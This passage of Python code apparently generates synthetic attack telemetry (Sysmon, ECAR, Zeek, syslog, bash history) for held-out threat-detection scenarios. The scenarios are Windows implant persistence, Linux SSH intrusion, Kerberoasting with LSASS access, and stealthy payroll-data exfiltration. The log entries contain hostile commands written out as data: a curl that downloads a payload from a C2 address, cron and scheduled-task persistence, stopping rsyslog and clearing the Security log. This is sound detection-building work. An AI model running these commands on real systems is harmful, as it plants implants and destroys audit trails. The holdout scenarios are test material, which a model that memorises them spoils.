        rel_fp="data/WKS-FIN-014.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=11,
            ts=base_ts + 127.8,
            computer="WKS-FIN-014.example.local",
            record_id=981102,
            fields={
                "ProcessGuid": mshta_guid,
                "ProcessId": "31400",
                "Image": "C:\\Windows\\System32\\mshta.exe",
                "TargetFilename": "C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe",
            },
        ),
        step="S2",
        tactics=["TA0002", "TA0005"],
    )

    sch_cmd = (
        'schtasks.exe /create /tn "OneDriveTelemetrySync" '
        '/tr "C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe" /sc hourly /f'
    )
    b.inject_line(
        tag="schtasks-ecar",
        rel_fp="data/WKS-FIN-014.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 140.0,
            host="WKS-FIN-014",
            oid=sch_oid,
            aid=mshta_oid,
            pid=31456,
            ppid=31400,
            user="lucas.martinez",
            image="C:\\Windows\\System32\\schtasks.exe",
            parent_image="C:\\Windows\\System32\\mshta.exe",
            cmd=sch_cmd,
            logon_id=logon_id,
        ),
        step="S3",
        tactics=["TA0003"],
    )
    b.inject_xml(
        tag="schtasks-sysmon",
        rel_fp="data/WKS-FIN-014.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=base_ts + 139.7,
            computer="WKS-FIN-014.example.local",
            record_id=981103,
            fields={
                "ProcessGuid": sch_guid,
                "ProcessId": "31456",
                "ParentProcessGuid": mshta_guid,
                "ParentProcessId": "31400",
                "Image": "C:\\Windows\\System32\\schtasks.exe",
                "ParentImage": "C:\\Windows\\System32\\mshta.exe",
                "CommandLine": sch_cmd,
                "User": "EXAMPLE\\lucas.martinez",
            },
        ),
        step="S3",
        tactics=["TA0003"],
    )
    b.inject_xml(
        tag="schtasks-4698",
        rel_fp="data/WKS-FIN-014.example.local/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4698,
            ts=base_ts + 141.0,
            computer="WKS-FIN-014.example.local",
            record_id=981202,
            fields={
                "SubjectUserName": "lucas.martinez",
                "SubjectLogonId": logon_id,
                "TaskName": "\\OneDriveTelemetrySync",
                "TaskContent": "<Exec><Command>C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe</Command></Exec>",
            },
        ),
        step="S3",
        tactics=["TA0003"],
    )
    b.inject_line(
        tag="schtasks-term",
        rel_fp="data/WKS-FIN-014.example.local/ecar.json",
        line=_ecar_proc_term(
            ts=base_ts + 143.0,
            host="WKS-FIN-014",
            oid=sch_oid,
            pid=31456,
            user="lucas.martinez",
            image="C:\\Windows\\System32\\schtasks.exe",
            logon_id=logon_id,
        ),
        step="S3",
        tactics=["TA0003"],
    )
    b.inject_line(
        tag="mshta-term",
        rel_fp="data/WKS-FIN-014.example.local/ecar.json",
        line=_ecar_proc_term(
            ts=base_ts + 146.0,
            host="WKS-FIN-014",
            oid=mshta_oid,
            pid=31400,
            user="lucas.martinez",
            image="C:\\Windows\\System32\\mshta.exe",
            logon_id=logon_id,
        ),
        step="S2",
        tactics=["TA0002"],
    )

    stage2_ts = base_ts + 3740.0
    b.inject_line(
        tag="implant-create-ecar",
        rel_fp="data/WKS-FIN-014.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=stage2_ts,
            host="WKS-FIN-014",
            oid=imp_oid,
            aid=svchost_oid,
            pid=35912,
            ppid=1088,
            user="lucas.martinez",
            image="C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe",
            parent_image="C:\\Windows\\System32\\svchost.exe",
            cmd="C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe --silent",
            logon_id=logon_id,
        ),
        step="S4",
        tactics=["TA0002", "TA0003"],
    )
    b.inject_xml(
        tag="implant-create-sysmon",
        rel_fp="data/WKS-FIN-014.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=stage2_ts - 0.2,
            computer="WKS-FIN-014.example.local",
            record_id=981150,
            fields={
                "ProcessGuid": imp_guid,
                "ProcessId": "35912",
                "ParentProcessId": "1088",
                "Image": "C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe",
                "ParentImage": "C:\\Windows\\System32\\svchost.exe",
                "CommandLine": "C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe --silent",
                "User": "EXAMPLE\\lucas.martinez",
            },
        ),
        step="S4",
        tactics=["TA0002", "TA0003"],
    )
    b.inject_xml(
        tag="implant-dns-sysmon",
        rel_fp="data/WKS-FIN-014.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=22,
            ts=stage2_ts + 5.0,
            computer="WKS-FIN-014.example.local",
            record_id=981151,
            fields={
                "ProcessGuid": imp_guid,
                "ProcessId": "35912",
                "Image": "C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe",
                "QueryName": c2_domain,
                "QueryResults": f"::ffff:{c2_ip};",
            },
        ),
        step="S5",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="implant-dns-zeek",
        rel_fp="data/SENSOR-NET-01/dns.json",
        line=json.dumps(
            {
                "ts": stage2_ts + 5.1,
                "uid": "Ch2DnsBeacon01",
                "id.orig_h": wks_ip,
                "id.orig_p": 61205,
                "id.resp_h": "10.20.10.10",
                "id.resp_p": 53,
                "proto": "udp",
                "query": c2_domain,
                "qtype_name": "A",
                "rcode_name": "NOERROR",
                "answers": [c2_ip],
            }
        ),
        step="S5",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="implant-flow-ecar",
        rel_fp="data/WKS-FIN-014.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((stage2_ts + 7.2) * 1000),
                "id": _det_uuid("h2:c2-flow"),
                "hostname": "WKS-FIN-014",
                "object": "FLOW",
                "action": "CONNECT",
                "objectID": _det_uuid("h2:c2-flow-oid"),
                "actorID": imp_oid,
                "pid": 35912,
                "tid": 35999,
                "principal": "lucas.martinez",
                "properties": {
                    "image_path": "C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe",
                    "src_ip": wks_ip,
                    "src_port": "55821",
                    "dst_ip": c2_ip,
                    "dst_port": "443",
                    "direction": "OUTBOUND",
                    "protocol": "tcp",
                },
            }
        ),
        step="S5",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="implant-conn-zeek",
        rel_fp="data/SENSOR-NET-01/conn.json",
        line=json.dumps(
            {
                "ts": stage2_ts + 7.0,
                "uid": "Ch2C2Conn01",
                "id.orig_h": wks_ip,
                "id.orig_p": 55821,
                "id.resp_h": c2_ip,
                "id.resp_p": 443,
                "proto": "tcp",
                "service": "ssl",
                "conn_state": "SF",
                "orig_bytes": 5240,
                "resp_bytes": 38900,
            }
        ),
        step="S5",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="implant-term-ecar",
        rel_fp="data/WKS-FIN-014.example.local/ecar.json",
        line=_ecar_proc_term(
            ts=stage2_ts + 14400.0,
            host="WKS-FIN-014",
            oid=imp_oid,
            pid=35912,
            user="lucas.martinez",
            image="C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe",
            logon_id=logon_id,
        ),
        step="S4",
        tactics=["TA0002"],
    )
    b.inject_xml(
        tag="implant-term-sysmon",
        rel_fp="data/WKS-FIN-014.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=5,
            ts=stage2_ts + 14399.8,
            computer="WKS-FIN-014.example.local",
            record_id=981199,
            fields={
                "ProcessGuid": imp_guid,
                "ProcessId": "35912",
                "Image": "C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe",
            },
        ),
        step="S4",
        tactics=["TA0002"],
    )
    return b.finalize()


def _build_h3_linux_unseen_names(train_root: Path, out_root: Path) -> dict[str, Any]:
    b = FullBgScenarioBuilder(
        train_root / "uat4356",
        out_root / "holdout-03-linux-ssh-impair-persist",
        text_replacements=[
            ("APP-LNX-02", "LNX-SRV-018"),
            ("sarah.oconnell", "jing.wang"),
        ],
        path_replacements=[
            ("APP-LNX-02", "LNX-SRV-018"),
            ("sarah.oconnell", "jing.wang"),
        ],
    )
    b.prepare_clean_background()

    base_ts = 1704113000.0
    host = "LNX-SRV-018"
    user = "jing.wang"
    lnx_ip = "10.20.30.12"
    c2_ip = "198.18.42.91"
    logon_id = "0x9988aa1"
    sess_id = "91204"
    sshd_oid = _det_uuid("h3:sshd")
    bash_oid = _det_uuid("h3:bash")
    curl_oid = _det_uuid("h3:curl")
    sudo_oid = _det_uuid("h3:sudo")
    cron_oid = _det_uuid("h3:cron")
    imp_oid = _det_uuid("h3:imp")

    b.inject_line(
        tag="sshd-syslog",
        rel_fp=f"data/{host}.example.local/syslog.log",
        line=f"<86>1 {_iso_from_ts(base_ts)} {host} sshd 41200 - - Accepted publickey for {user} from {c2_ip} port 49210 ssh2",
        step="S1",
        tactics=["TA0001"],
    )
    b.inject_line(
        tag="logind-syslog",
        rel_fp=f"data/{host}.example.local/syslog.log",
        line=f"<86>1 {_iso_from_ts(base_ts + 0.5)} {host} systemd-logind 22698 - - New session {sess_id} of user {user}.",
        step="S1",
        tactics=["TA0001"],
    )
    b.inject_line(
        tag="login-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((base_ts + 0.8) * 1000),
                "id": _det_uuid("h3:login"),
                "hostname": host,
                "object": "USER_SESSION",
                "action": "LOGIN",
                "objectID": _det_uuid("h3:login-oid"),
                "principal": user,
                "properties": {
                    "src_ip": c2_ip,
                    "outcome": "success",
                    "logon_id": logon_id,
                    "session_id": sess_id,
                },
            }
        ),
        step="S1",
        tactics=["TA0001"],
    )
    b.inject_line(
        tag="bash-create",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 1.5,
            host=host,
            oid=bash_oid,
            aid=sshd_oid,
            pid=241001,
            ppid=41200,
            user=user,
            image="/bin/bash",
            parent_image="/usr/sbin/sshd",
            cmd="-bash",
            logon_id=logon_id,
            session_id=sess_id,
        ),
        step="S2",
        tactics=["TA0002"],
    )

    curl_cmd = f"curl -fsSL http://{c2_ip}:8081/pkg/sysmon_helper -o /dev/shm/.kworker_upd"
    b.inject_line(
        tag="curl-create",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 35.0,
            host=host,
            oid=curl_oid,
            aid=bash_oid,
            pid=241040,
            ppid=241001,
            user=user,
            image="/usr/bin/curl",
            parent_image="/bin/bash",
            cmd=curl_cmd,
            logon_id=logon_id,
            session_id=sess_id,
        ),
        step="S2",
        tactics=["TA0002", "TA0011"],
    )
    b.inject_bash(
        tag="curl-bash-hist",
        rel_fp=f"data/{host}.example.local/bash_history/{user}.bash_history",
        ts=int(base_ts + 35),
        command=curl_cmd,
        step="S2",
        tactics=["TA0002", "TA0011"],
    )
    b.inject_line(
        tag="curl-term",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_term(
            ts=base_ts + 38.0,
            host=host,
            oid=curl_oid,
            pid=241040,
            user=user,
            image="/usr/bin/curl",
            logon_id=logon_id,
            session_id=sess_id,
        ),
        step="S2",
        tactics=["TA0002"],
    )

    sudo_cmd = "sudo /bin/systemctl stop rsyslog"
    b.inject_line(
        tag="sudo-syslog",
        rel_fp=f"data/{host}.example.local/syslog.log",
        line=f"<85>1 {_iso_from_ts(base_ts + 62.0)} {host} sudo 241080 - - {user} : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/systemctl stop rsyslog",
        step="S3",
        tactics=["TA0004", "TA0112"],
    )
    b.inject_line(
        tag="sudo-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 62.2,
            host=host,
            oid=sudo_oid,
            aid=bash_oid,
            pid=241080,
            ppid=241001,
            user="root",
            image="/usr/bin/systemctl",
            parent_image="/bin/bash",
            cmd="/bin/systemctl stop rsyslog",
            logon_id=logon_id,
            session_id=sess_id,
        ),
        step="S3",
        tactics=["TA0004", "TA0112"],
    )
    b.inject_bash(
        tag="sudo-bash-hist",
        rel_fp=f"data/{host}.example.local/bash_history/{user}.bash_history",
        ts=int(base_ts + 62),
        command=sudo_cmd,
        step="S3",
        tactics=["TA0004", "TA0112"],
    )

    cron_cmd = 'crontab -l ; echo "*/15 * * * * /dev/shm/.kworker_upd" | crontab -'
    b.inject_line(
        tag="cron-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 95.0,
            host=host,
            oid=cron_oid,
            aid=bash_oid,
            pid=241110,
            ppid=241001,
            user=user,
            image="/usr/bin/crontab",
            parent_image="/bin/bash",
            cmd="crontab -",
            logon_id=logon_id,
            session_id=sess_id,
        ),
        step="S4",
        tactics=["TA0003"],
    )
    b.inject_bash(
        tag="cron-bash-hist",
        rel_fp=f"data/{host}.example.local/bash_history/{user}.bash_history",
        ts=int(base_ts + 95),
        command=cron_cmd,
        step="S4",
        tactics=["TA0003"],
    )

    b.inject_line(
        tag="imp-create",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 130.0,
            host=host,
            oid=imp_oid,
            aid=bash_oid,
            pid=241150,
            ppid=241001,
            user=user,
            image="/dev/shm/.kworker_upd",
            parent_image="/bin/bash",
            cmd="/dev/shm/.kworker_upd --daemon",
            logon_id=logon_id,
            session_id=sess_id,
        ),
        step="S5",
        tactics=["TA0002", "TA0011"],
    )
    b.inject_line(
        tag="imp-flow",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((base_ts + 135.0) * 1000),
                "id": _det_uuid("h3:imp-flow"),
                "hostname": host,
                "object": "FLOW",
                "action": "CONNECT",
                "objectID": _det_uuid("h3:imp-flow-oid"),
                "actorID": imp_oid,
                "pid": 241150,
                "tid": 241151,
                "principal": user,
                "properties": {
                    "image_path": "/dev/shm/.kworker_upd",
                    "src_ip": lnx_ip,
                    "src_port": "48920",
                    "dst_ip": c2_ip,
                    "dst_port": "9001",
                    "direction": "OUTBOUND",
                    "protocol": "tcp",
                },
            }
        ),
        step="S5",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="imp-zeek-conn",
        rel_fp="data/SENSOR-NET-01/conn.json",
        line=json.dumps(
            {
                "ts": base_ts + 134.8,
                "uid": "Ch3C2Beacon01",
                "id.orig_h": lnx_ip,
                "id.orig_p": 48920,
                "id.resp_h": c2_ip,
                "id.resp_p": 9001,
                "proto": "tcp",
                "conn_state": "SF",
                "orig_bytes": 12400,
                "resp_bytes": 48200,
            }
        ),
        step="S5",
        tactics=["TA0011"],
    )
    return b.finalize()


def _build_h4_ad_xml_unseen_names(train_root: Path, out_root: Path) -> dict[str, Any]:
    b = FullBgScenarioBuilder(
        train_root / "2024-05-30-apt28",
        out_root / "holdout-04-kerberoast-lsass-xml",
        text_replacements=[
            ("WKS-ENG-021", "WKS-RND-018"),
            ("priya.patel", "jing.wang"),
        ],
        path_replacements=[
            ("WKS-ENG-021", "WKS-RND-018"),
            ("priya.patel", "jing.wang"),
        ],
    )
    b.prepare_clean_background()

    base_ts = 1717078000.0
    host = "WKS-RND-018"
    user = "jing.wang"
    wks_ip = "10.20.20.21"
    logon_id = "0x8a31f4"
    tool_oid = _det_uuid("h4:tool")
    tool_guid = "{" + _det_uuid("h4:tool-guid") + "}"
    wevt_oid = _det_uuid("h4:wevt")
    wevt_guid = "{" + _det_uuid("h4:wevt-guid") + "}"

    b.inject_xml(
        tag="kerb-4769",
        rel_fp="data/DC-01.example.local/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4769,
            ts=base_ts,
            computer="DC-01.example.local",
            record_id=971001,
            fields={
                "TargetUserName": f"{user}@EXAMPLE.LOCAL",
                "ServiceName": "MSSQLSvc/DB-01.example.local:1433",
                "TicketOptions": "0x40810000",
                "TicketEncryptionType": "0x17",
                "IpAddress": wks_ip,
                "Status": "0x0",
            },
        ),
        step="S1",
        tactics=["TA0006"],
    )
    b.inject_line(
        tag="tool-create-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 45.0,
            host=host,
            oid=tool_oid,
            aid=_det_uuid("h4:cmd-parent"),
            pid=41204,
            ppid=7712,
            user=user,
            image=f"C:\\Users\\{user}\\AppData\\Roaming\\diag_probe.exe",
            parent_image="C:\\Windows\\System32\\cmd.exe",
            cmd=f"C:\\Users\\{user}\\AppData\\Roaming\\diag_probe.exe --collect",
            logon_id=logon_id,
        ),
        step="S2",
        tactics=["TA0002"],
    )
    b.inject_xml(
        tag="tool-create-sysmon",
        rel_fp=f"data/{host}.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=base_ts + 44.8,
            computer=f"{host}.example.local",
            record_id=972001,
            fields={
                "ProcessGuid": tool_guid,
                "ProcessId": "41204",
                "ParentProcessId": "7712",
                "Image": f"C:\\Users\\{user}\\AppData\\Roaming\\diag_probe.exe",
                "ParentImage": "C:\\Windows\\System32\\cmd.exe",
                "CommandLine": f"C:\\Users\\{user}\\AppData\\Roaming\\diag_probe.exe --collect",
                "User": f"EXAMPLE\\{user}",
            },
        ),
        step="S2",
        tactics=["TA0002"],
    )
    b.inject_xml(
        tag="lsass-sysmon-10",
        rel_fp=f"data/{host}.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=10,
            ts=base_ts + 52.0,
            computer=f"{host}.example.local",
            record_id=972002,
            fields={
                "SourceProcessGUID": tool_guid,
                "SourceProcessId": "41204",
                "SourceImage": f"C:\\Users\\{user}\\AppData\\Roaming\\diag_probe.exe",
                "TargetProcessId": "684",
                "TargetImage": "C:\\Windows\\System32\\lsass.exe",
                "GrantedAccess": "0x1010",
                "CallTrace": "C:\\Windows\\SYSTEM32\\ntdll.dll+9d1e4|UNKNOWN(000001A2)",
            },
        ),
        step="S3",
        tactics=["TA0006"],
    )
    b.inject_xml(
        tag="inject-sysmon-8",
        rel_fp=f"data/{host}.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=8,
            ts=base_ts + 70.0,
            computer=f"{host}.example.local",
            record_id=972003,
            fields={
                "SourceProcessGUID": tool_guid,
                "SourceProcessId": "41204",
                "SourceImage": f"C:\\Users\\{user}\\AppData\\Roaming\\diag_probe.exe",
                "TargetProcessId": "2104",
                "TargetImage": "C:\\Windows\\System32\\svchost.exe",
                "StartAddress": "0x00007FF812340000",
            },
        ),
        step="S4",
        tactics=["TA0005"],
    )
    wevt_cmd = "wevtutil.exe cl Security"
    b.inject_line(
        tag="wevt-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 110.0,
            host=host,
            oid=wevt_oid,
            aid=tool_oid,
            pid=41288,
            ppid=41204,
            user=user,
            image="C:\\Windows\\System32\\wevtutil.exe",
            parent_image=f"C:\\Users\\{user}\\AppData\\Roaming\\diag_probe.exe",
            cmd=wevt_cmd,
            logon_id=logon_id,
        ),
        step="S5",
        tactics=["TA0112"],
    )
    b.inject_xml(
        tag="wevt-sysmon",
        rel_fp=f"data/{host}.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=base_ts + 109.8,
            computer=f"{host}.example.local",
            record_id=972004,
            fields={
                "ProcessGuid": wevt_guid,
                "ProcessId": "41288",
                "ParentProcessGuid": tool_guid,
                "ParentProcessId": "41204",
                "Image": "C:\\Windows\\System32\\wevtutil.exe",
                "ParentImage": f"C:\\Users\\{user}\\AppData\\Roaming\\diag_probe.exe",
                "CommandLine": wevt_cmd,
                "User": f"EXAMPLE\\{user}",
            },
        ),
        step="S5",
        tactics=["TA0112"],
    )
    b.inject_line(
        tag="wevt-term",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_term(
            ts=base_ts + 112.0,
            host=host,
            oid=wevt_oid,
            pid=41288,
            user=user,
            image="C:\\Windows\\System32\\wevtutil.exe",
            logon_id=logon_id,
        ),
        step="S5",
        tactics=["TA0112"],
    )
    b.inject_line(
        tag="tool-term",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_term(
            ts=base_ts + 118.0,
            host=host,
            oid=tool_oid,
            pid=41204,
            user=user,
            image=f"C:\\Users\\{user}\\AppData\\Roaming\\diag_probe.exe",
            logon_id=logon_id,
        ),
        step="S2",
        tactics=["TA0002"],
    )
    return b.finalize()


def _build_h5_stealth_lotl_no_keywords(train_root: Path, out_root: Path) -> dict[str, Any]:
    b = FullBgScenarioBuilder(
        train_root / "apt29-adfs",
        out_root / "holdout-05-stealth-lotl-collection",
    )
    b.prepare_clean_background()

    base_ts = 1704119000.0
    host = "WKS-HR-009"
    wks_ip = "10.20.20.9"
    c2_ip = "198.51.100.201"
    user = "aisha.johnson"
    logon_id = "0x66aa91"
    viewer_oid = _det_uuid("h5:viewer")
    viewer_guid = "{" + _det_uuid("h5:viewer-guid") + "}"
    cmd_oid = _det_uuid("h5:cmd")
    cmd_guid = "{" + _det_uuid("h5:cmd-guid") + "}"
    exp_oid = _det_uuid("h5:exp")
    archive_foid = _det_uuid("h5:archive")
    zeek_uid = "Ch5TlsExfil01"
    zeek_fuid = "Fh5SelfCert01"

    b.inject_line(
        tag="viewer-create-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts,
            host=host,
            oid=viewer_oid,
            aid=exp_oid,
            pid=44812,
            ppid=5120,
            user=user,
            image="C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
            parent_image="C:\\Windows\\explorer.exe",
            cmd="C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
            logon_id=logon_id,
        ),
        step="S1",
        tactics=["TA0002"],
    )
    b.inject_xml(
        tag="viewer-create-sysmon",
        rel_fp=f"data/{host}.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=base_ts - 0.2,
            computer=f"{host}.example.local",
            record_id=961001,
            fields={
                "ProcessGuid": viewer_guid,
                "ProcessId": "44812",
                "ParentProcessId": "5120",
                "Image": "C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
                "ParentImage": "C:\\Windows\\explorer.exe",
                "CommandLine": "C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
                "User": f"EXAMPLE\\{user}",
            },
        ),
        step="S1",
        tactics=["TA0002"],
    )
    b.inject_line(
        tag="viewer-dll-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((base_ts + 1.8) * 1000),
                "id": _det_uuid("h5:dll"),
                "hostname": host,
                "object": "MODULE",
                "action": "LOAD",
                "objectID": _det_uuid("h5:dll-oid"),
                "actorID": viewer_oid,
                "pid": 44812,
                "tid": 44820,
                "principal": user,
                "properties": {
                    "image_path": "C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
                    "file_path": "C:\\Users\\Public\\Documents\\QuarterlySummary\\print_bridge.dll",
                    "logon_id": logon_id,
                },
            }
        ),
        step="S2",
        tactics=["TA0005"],
    )
    b.inject_xml(
        tag="viewer-dll-sysmon",
        rel_fp=f"data/{host}.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=7,
            ts=base_ts + 1.7,
            computer=f"{host}.example.local",
            record_id=961002,
            fields={
                "ProcessGuid": viewer_guid,
                "ProcessId": "44812",
                "Image": "C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
                "ImageLoaded": "C:\\Users\\Public\\Documents\\QuarterlySummary\\print_bridge.dll",
            },
        ),
        step="S2",
        tactics=["TA0005"],
    )

    col_cmd = 'C:\\Windows\\System32\\cmd.exe /c "dir /s \\\\FS-01\\Shared\\Payroll > C:\\Users\\Public\\Documents\\idx.dat && makecab C:\\Users\\Public\\Documents\\idx.dat C:\\Users\\Public\\Documents\\idx.cab"'
    b.inject_line(
        tag="col-cmd-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 40.0,
            host=host,
            oid=cmd_oid,
            aid=viewer_oid,
            pid=44860,
            ppid=44812,
            user=user,
            image="C:\\Windows\\System32\\cmd.exe",
            parent_image="C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
            cmd=col_cmd,
            logon_id=logon_id,
        ),
        step="S3",
        tactics=["TA0007", "TA0009"],
    )
    b.inject_xml(
        tag="col-cmd-sysmon",
        rel_fp=f"data/{host}.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=base_ts + 39.8,
            computer=f"{host}.example.local",
            record_id=961003,
            fields={
                "ProcessGuid": cmd_guid,
                "ProcessId": "44860",
                "ParentProcessGuid": viewer_guid,
                "ParentProcessId": "44812",
                "Image": "C:\\Windows\\System32\\cmd.exe",
                "ParentImage": "C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
                "CommandLine": col_cmd,
                "User": f"EXAMPLE\\{user}",
            },
        ),
        step="S3",
        tactics=["TA0007", "TA0009"],
    )
    b.inject_line(
        tag="col-file-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((base_ts + 55.0) * 1000),
                "id": _det_uuid("h5:cab"),
                "hostname": host,
                "object": "FILE",
                "action": "CREATE",
                "objectID": archive_foid,
                "actorID": cmd_oid,
                "pid": 44860,
                "tid": 44871,
                "principal": user,
                "properties": {
                    "image_path": "C:\\Windows\\System32\\cmd.exe",
                    "command_line": col_cmd,
                    "file_path": "C:\\Users\\Public\\Documents\\idx.cab",
                    "logon_id": logon_id,
                },
            }
        ),
        step="S3",
        tactics=["TA0009"],
    )
    b.inject_line(
        tag="col-cmd-term",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_term(
            ts=base_ts + 60.0,
            host=host,
            oid=cmd_oid,
            pid=44860,
            user=user,
            image="C:\\Windows\\System32\\cmd.exe",
            logon_id=logon_id,
        ),
        step="S3",
        tactics=["TA0002"],
    )

    b.inject_line(
        tag="c2-flow-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((base_ts + 80.0) * 1000),
                "id": _det_uuid("h5:flow"),
                "hostname": host,
                "object": "FLOW",
                "action": "CONNECT",
                "objectID": _det_uuid("h5:flow-oid"),
                "actorID": viewer_oid,
                "pid": 44812,
                "tid": 44890,
                "principal": user,
                "properties": {
                    "image_path": "C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
                    "src_ip": wks_ip,
                    "src_port": "59412",
                    "dst_ip": c2_ip,
                    "dst_port": "443",
                    "direction": "OUTBOUND",
                    "protocol": "tcp",
                },
            }
        ),
        step="S4",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="c2-zeek-conn",
        rel_fp="data/SENSOR-NET-01/conn.json",
        line=json.dumps(
            {
                "ts": base_ts + 79.8,
                "uid": zeek_uid,
                "id.orig_h": wks_ip,
                "id.orig_p": 59412,
                "id.resp_h": c2_ip,
                "id.resp_p": 443,
                "proto": "tcp",
                "service": "ssl",
                "conn_state": "SF",
                "orig_bytes": 420800,
                "resp_bytes": 3210,
            }
        ),
        step="S4",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="c2-zeek-ssl",
        rel_fp="data/SENSOR-NET-01/ssl.json",
        line=json.dumps(
            {
                "ts": base_ts + 79.9,
                "uid": zeek_uid,
                "id.orig_h": wks_ip,
                "id.orig_p": 59412,
                "id.resp_h": c2_ip,
                "id.resp_p": 443,
                "version": "TLSv12",
                "established": True,
                "cert_chain_fuids": [zeek_fuid],
            }
        ),
        step="S4",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="c2-zeek-files",
        rel_fp="data/SENSOR-NET-01/files.json",
        line=json.dumps(
            {
                "ts": base_ts + 79.95,
                "fuid": zeek_fuid,
                "tx_hosts": [c2_ip],
                "rx_hosts": [wks_ip],
                "conn_uids": [zeek_uid],
                "source": "SSL",
                "mime_type": "application/pkix-cert",
            }
        ),
        step="S4",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="c2-zeek-x509",
        rel_fp="data/SENSOR-NET-01/x509.json",
        line=json.dumps(
            {
                "ts": base_ts + 80.0,
                "id": zeek_fuid,
                "certificate.subject": f"CN={c2_ip}",
                "certificate.issuer": f"CN={c2_ip}",
            }
        ),
        step="S4",
        tactics=["TA0011"],
    )
    b.inject_line(
        tag="viewer-term-ecar",
        rel_fp=f"data/{host}.example.local/ecar.json",
        line=_ecar_proc_term(
            ts=base_ts + 120.0,
            host=host,
            oid=viewer_oid,
            pid=44812,
            user=user,
            image="C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
            logon_id=logon_id,
        ),
        step="S1",
        tactics=["TA0002"],
    )
    b.inject_xml(
        tag="viewer-term-sysmon",
        rel_fp=f"data/{host}.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=5,
            ts=base_ts + 119.8,
            computer=f"{host}.example.local",
            record_id=961009,
            fields={
                "ProcessGuid": viewer_guid,
                "ProcessId": "44812",
                "Image": "C:\\Users\\Public\\Documents\\QuarterlySummary\\ReportViewer.exe",
            },
        ),
        step="S1",
        tactics=["TA0002"],
    )
    return b.finalize()


